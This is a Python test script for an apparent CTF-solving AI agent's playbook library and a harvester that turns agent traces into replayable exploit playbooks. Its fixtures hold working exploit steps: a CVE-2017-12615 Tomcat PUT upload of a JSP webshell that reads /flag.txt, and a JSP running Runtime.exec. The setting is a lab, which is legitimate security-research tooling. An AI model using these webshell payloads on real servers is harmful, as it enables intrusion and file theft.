"""Self-check for the chain library (chains/*.md) and its wiring."""

from __future__ import annotations

import asyncio
import json
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from backend import chains  # noqa: E402

EXPECTED = {
    "misc/python-jail-escape",
    "misc/photo-geolocation",
    "re/upx-garble-go",
    "pwn/ret2text-rop",
    "misc/encoding-layers",
    "re/miniprogram-js",
    "misc/enigma-and-traffic",
    "crypto/poly-rsa",
    "re/pyc-and-qrcode",
    "re/apk-reverse",
    "web/chat-race-pipelining",
}


def check_library() -> None:
    catalog = chains.catalog()
    assert len(catalog) >= 9, f"expected >=9 chains, got {len(catalog)}"
    names = {chain.name for chain in catalog}
    missing = EXPECTED - names
    assert not missing, f"missing chains: {missing}"
    assert len(names) == len(catalog), "duplicate chain names"
    for chain in catalog:
        assert chain.description, f"{chain.name} has no description"
        assert chain.when_to_use, f"{chain.name} has no when_to_use"
        assert len(chain.stages) >= 3, f"{chain.name} has only {len(chain.stages)} stages"
        assert "判据" in chain.body, f"{chain.name} never states 判据"
        assert "失败分支" in chain.body, f"{chain.name} never states 失败分支"
        for index in range(1, len(chain.stages) + 1):
            assert f"## {index}." in chain.body, f"{chain.name} misses section {index}"
    print(f"library ok: {len(catalog)} chains, {sum(len(c.stages) for c in catalog)} stages")


def check_index_and_match() -> None:
    text = chains.index_text("re", limit=1200)
    assert text, "index is empty"
    assert "→" in text, "index does not show the stage skeleton"
    assert len(text) <= 1200, "index exceeds the prompt budget"
    hits = chains.match("REVRESE", "cefsimple.exe 附件 upx garble go", limit=2)
    assert hits, "match() found nothing for a RE/UPX challenge"
    assert hits[0].name == "re/upx-garble-go", f"expected the UPX chain first, got {hits[0].name}"
    assert not chains.match("crypto", "totally unrelated words", limit=2), "unrelated text matched"
    # Same direction but nothing in common must not borrow another chain's playbook.
    assert not chains.match("REVRESE", "一道没有任何线索的二进制题", limit=2), (
        "category-only match leaked a recommendation"
    )
    assert chains.match("REVRESE", "UPX 壳 garble Golang", limit=1)[0].name == "re/upx-garble-go"
    # The 11-07 batch: a miniprogram must land on its own chain, not the UPX one.
    js = chains.match("REVRESE", "天际线 miniprogram javascript solve.js 混淆", limit=1)
    assert js and js[0].name == "re/miniprogram-js", f"expected miniprogram chain, got {js}"
    enigma = chains.match("MISC", "Enigma 密码机 报文 pcap 冰蝎", limit=1)
    assert enigma and enigma[0].name == "misc/enigma-and-traffic", f"expected enigma chain, got {enigma}"
    # Crypto: a task.py + output.txt variant must land on the polynomial-RSA chain.
    poly = chains.match("CRYPTO", "task.py output.txt 多项式 resultant 迹 RSA 变体", limit=1)
    pyc = chains.match("REVRESE", "chall.pyc pyc 反编译 二维码 qrcode 图片碎片", limit=1)
    assert pyc and pyc[0].name == "re/pyc-and-qrcode", [c.name for c in pyc]
    apk = chains.match("REVRESE", "chall.apk apk 反编译 jadx smali AndroidManifest", limit=1)
    chat = chains.match("WEB", "聊天室 chat 数到500 机器人每10秒发0 重置", limit=1)
    assert chat and chat[0].name == "web/chat-race-pipelining", [c.name for c in chat]
    assert apk and apk[0].name == "re/apk-reverse", [c.name for c in apk]
    assert poly and poly[0].name == "crypto/poly-rsa", f"expected poly-rsa chain, got {poly}"
    print("index/match ok")


def check_body_and_tool() -> None:
    text = chains.body("pwn/ret2text-rop")
    assert text and "阶段：" in text and "checksec" in text
    assert chains.body("does/not-exist") is None

    from backend.tools.chain_tool import use_chain

    class FakeCtx:
        class deps:  # noqa: N801 - tiny stub
            class settings:  # noqa: N801
                chains_dir = "chains"

    loaded = asyncio.run(use_chain(FakeCtx(), "misc/encoding-layers"))
    assert "逐层解码" in loaded
    unknown = asyncio.run(use_chain(FakeCtx(), "nope"))
    assert unknown.startswith("Unknown chain"), unknown
    print("body/tool ok")


def check_drafts_are_hidden() -> None:
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp)
        (root / "re").mkdir()
        (root / "re" / "real.md").write_text(
            "---\nname: re/real\ndescription: d\nwhen_to_use: w\ncategories: [re]\nstages: [a, b, c]\n---\n## 1. a\n判据：x\n",
            encoding="utf-8",
        )
        (root / "_drafts").mkdir()
        (root / "_drafts" / "draft.md").write_text(
            "---\nname: draft/x\ndescription: d\nwhen_to_use: w\ncategories: [re]\nstages: [a]\n---\nbody\n",
            encoding="utf-8",
        )
        found = chains.catalog(root)
        assert [chain.name for chain in found] == ["re/real"], [c.name for c in found]
    print("drafts hidden ok")


def check_report() -> None:
    from scripts import chain_report

    report = chain_report.build_report()
    assert report["chains"] >= 3, report
    assert report["stages"] >= 9, report
    assert "re" in report["per_direction"]
    assert report["per_direction"]["re"]["chains"] >= 1
    print(f"report ok: {report['chains']} chains / {report['stages']} stages / hits {report['hits']}")


def check_harvester() -> None:
    from scripts import harvest_chain

    with tempfile.TemporaryDirectory() as tmp:
        trace = Path(tmp) / "trace-Demo-deepseek-flash-1.jsonl"
        events = [
            {"type": "start", "challenge": "Demo", "category": "REVRESE"},
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "ls -la /challenge/distfiles"})},
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "strings -n 8 ./chal"})},
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "objdump -d ./chal | head"})},
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "python3 solve.py"})},
            {"type": "tool_call", "tool": "submit_flag", "args": json.dumps({"flag": "DASCTF{x}", "evidence": "y"})},
        ]
        trace.write_text("\n".join(json.dumps(e, ensure_ascii=False) for e in events), encoding="utf-8")
        meta, calls = harvest_chain.parse_trace(trace)
        # The `ls /challenge/distfiles` probe is harness scaffolding, not part of
        # the solution, so the harvester drops it on purpose.
        assert meta["challenge"] == "Demo" and len(calls) == 4
        stages = harvest_chain.build_stages(calls)
        titles = [stage.title for stage in stages]
        assert titles[0] == "侦察", titles
        assert "静态分析" in titles and "验证与提交" in titles, titles
        text = harvest_chain.render(meta, trace.name, stages)
        assert "stages: [1. 侦察" in text and "判据：TODO" in text

        # ---- pentest draft: the three things that make it a playbook --------
        # (a) recognition signal, (b) the *full* last exploit command, (c) the
        # model's own evidence.  All three must survive verbatim; a 140-char
        # stage snippet is not enough to replay a payload next time.
        payload = (
            "python3 - <<'PY'\n"
            "import requests\n"
            "u = 'http://host.docker.internal:8080/shell.jsp/'\n"
            "data = '<% out.print(new java.io.FileInputStream(\"/flag.txt\")); %>'\n"
            "r = requests.put(u, data=data)\n"
            "print(r.status_code, r.text[:80])\n"
            "PY"
        )
        plan_text = (
            "【PLAN · update_plan】\n"
            "HYPOTHESIS: CVE-2017-12615 PUT 上传 jsp\n"
            "RULED OUT (2, 别重试): /manager/html 401 | 8080 直连被拒\n"
            "EVIDENCE: Server: Apache-Coyote/1.1 | PUT /shell.jsp/ 返回 201\n"
            "TODO:\n"
            "  [ ] 读 /flag.txt\n"
            "  [x] 确认版本\n"
        )
        pentest = Path(tmp) / "trace-Web-acc710-deepseek-flash-2.jsonl"
        events = [
            {"type": "start", "challenge": "web-acc710", "category": "WEB"},
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "curl -s -D- http://host.docker.internal:8080/"})},
            {"type": "tool_result", "tool": "bash", "result": "HTTP/1.1 200 OK\r\n< Server: Apache-Coyote/1.1\r\nX-Powered-By: Servlet/3.1\r\n"},
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "curl -s http://127.0.0.1:8080/"})},
            {"type": "tool_result", "tool": "bash", "result": "curl: (7) Failed to connect to 127.0.0.1 port 8080: Connection refused"},
            # Error-page titles are symptoms of a probe, not product
            # fingerprints; they must not be promoted to 触发信号.
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "curl -s http://host.docker.internal:8080/missing"})},
            {"type": "tool_result", "tool": "bash", "result": "<title>HTTP Status 404 – Not Found</title>"},
            # The upload that plants shell.jsp must travel with the final
            # trigger command, otherwise the payload cannot be replayed.
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "curl -s -X PUT http://host.docker.internal:8080/shell.jsp/ --data-binary @shell.jsp -H 'Content-Type: text/plain'"})},
            {"type": "tool_result", "tool": "bash", "result": "201"},
            {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": payload})},
            {"type": "tool_result", "tool": "bash", "result": "201 <flag>在容器里</flag>"},
            {"type": "tool_call", "tool": "submit_flag", "args": json.dumps({"flag": "flag{c0ffee}", "evidence": "GET /shell.jsp/ 回显了 /flag.txt 内容"})},
        ]
        pentest.write_text("\n".join(json.dumps(e, ensure_ascii=False) for e in events), encoding="utf-8")
        draft_dir = harvest_chain.DRAFT_DIR
        harvest_chain.DRAFT_DIR = Path(tmp) / "_drafts"
        try:
            written = harvest_chain.harvest(pentest, profile="pentest", plan_text=plan_text)
            assert written is not None
            draft = written.read_text(encoding="utf-8")
            written_noplan = harvest_chain.harvest(pentest, profile="pentest", plan_text="")
            assert written_noplan is not None
            draft_noplan = written_noplan.read_text(encoding="utf-8")
        finally:
            harvest_chain.DRAFT_DIR = draft_dir
        assert "## 触发信号" in draft and "Server: Apache-Coyote/1.1" in draft, draft[:800]
        assert "HTTP Status" not in draft, "an error page title was advertised as a fingerprint"
        assert "侦察动作：`curl -s -D- http://host.docker.internal:8080/`" in draft
        assert "127.0.0.1:8080" not in draft.split("## 关键 payload")[0], "dead recon command in 触发信号"
        assert "## 关键 payload" in draft and payload in draft, "final payload was truncated"
        payload_section = draft.split("## 关键 payload")[1].split("## 判据")[0]
        assert "先落地" in payload_section, "upload that plants the webshell was dropped"
        assert "PUT http://host.docker.internal:8080/shell.jsp/" in payload_section
        assert "## 判据" in draft and "回显了 /flag.txt 内容" in draft
        assert "## 实测记录" in draft and "**HYPOTHESIS**：CVE-2017-12615 PUT" in draft
        assert "- /manager/html 401" in draft and "- 8080 直连被拒" in draft
        assert "[ ] 读 /flag.txt" in draft, "TODO lines from plan.render() were dropped"
        # submit_flag is verification, not an exploit step: its JSON must not
        # leak into the stage list as a fake action.
        assert "flag{c0ffee}" not in draft, "submit_flag JSON leaked into the draft"
        assert "判据：上次实测最后一步返回" in draft, "per-stage criterion was left as TODO"
        assert "失败分支：`" in draft and "曾实测失败" in draft, "per-stage failure branch missing"
        # Without a model plan the draft still records the observable dead end
        # and says plainly that no hypothesis was written.
        assert "**HYPOTHESIS**：（本次 trace 没有" in draft_noplan
        assert "→ Connection refused" in draft_noplan, draft_noplan[:1200]
        # Services without Server/title headers must still yield a fingerprint:
        # Elasticsearch only says who it is in the JSON body.
        es = Path(tmp) / "trace-elasticsearch-CVE-2014-3120-flash-3.jsonl"
        es.write_text(
            "\n".join(
                json.dumps(e, ensure_ascii=False)
                for e in [
                    {"type": "start", "challenge": "elasticsearch · CVE-2014-3120"},
                    {"type": "tool_call", "tool": "bash", "args": json.dumps({"command": "curl -s http://host.docker.internal:9200/"})},
                    {"type": "tool_result", "tool": "bash", "result": '{\n  "name" : "node",\n  "tagline" : "You Know, for Search",\n  "number" : "1.1.1"\n}'},
                ]
            ),
            encoding="utf-8",
        )
        facts = harvest_chain.collect_facts(es)
        assert any("You Know" in signal for signal in facts.signals), facts.signals
        assert any("1.1.1" in signal for signal in facts.signals), facts.signals

        # Re-recon after a failed attempt is a new stage, not a duplicated
        # heading: the label must make the retry visible.
        dup = harvest_chain.build_stages(
            [
                ("bash", "ls -la /challenge/"),
                ("bash", "cd /challenge/workspace\ncat > s.jsp <<'EOF'\n<% Runtime.getRuntime().exec(\"id\"); %>\nEOF\ncurl -X PUT 'http://host.docker.internal:8080/1.jsp/' --data-binary @s.jsp"),
                ("bash", "curl -s 'http://host.docker.internal:8080/1.jsp?cmd=id'"),
            ],
            harvest_chain.PENTEST_BUCKETS,
        )
        assert [s.title for s in dup] == ["侦察/指纹", "利用与绕过", "侦察/指纹（复测 1）"], [s.title for s in dup]
    print("harvester ok")


def check_plan_memory_key() -> None:
    """The runner must park the plan in the solver's notebook, not the lab slug."""
    from backend import memory
    from scripts import vulhub_lab

    with tempfile.TemporaryDirectory() as tmp:
        old = memory.MEM_DIR
        memory.MEM_DIR = Path(tmp)
        try:
            vulhub_lab._write_plan_note("web-acc710", "")
            vulhub_lab._write_plan_note("web-acc710", "HYPOTHESIS: PUT jsp")
        finally:
            memory.MEM_DIR = old
        notebook = Path(tmp) / "web-acc710.md"
        assert notebook.exists(), "plan note was not written under the blind challenge name"
        lines = notebook.read_text(encoding="utf-8").splitlines()
        assert len(lines) == 2, lines
        assert "plan" in lines[0] and "runner 补记" in lines[0], lines[0]
        assert "HYPOTHESIS: PUT jsp" in lines[1], lines[1]
    print("plan memory key ok")


def check_wiring() -> None:
    solver = (ROOT / "backend" / "agents" / "solver.py").read_text(encoding="utf-8")
    prompts = (ROOT / "backend" / "prompts.py").read_text(encoding="utf-8")
    schema = (ROOT / "backend" / "settings_schema.py").read_text(encoding="utf-8")
    assets = (ROOT / "scripts" / "webui_assets.py").read_text(encoding="utf-8")
    webui = (ROOT / "scripts" / "webui.py").read_text(encoding="utf-8")
    assert "tools.append(use_chain)" in solver
    assert "chains_index=chains.index_text" in solver
    assert "chains_reco=chains_reco" in solver
    assert "use_chain(\\\"<上面的名字>\\\")" in prompts or "use_chain(" in prompts
    assert "这个方向已有的解题链" in prompts
    assert 'Setting("chains_enabled", "CHAINS_ENABLED"' in schema
    assert 'id="chains_enabled"' in assets
    assert 'argv.append("--no-chains")' in webui
    print("wiring ok")


def main() -> int:
    check_library()
    check_index_and_match()
    check_body_and_tool()
    check_drafts_are_hidden()
    check_report()
    check_harvester()
    check_plan_memory_key()
    check_wiring()
    print("ALL CHAIN CHECKS PASSED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
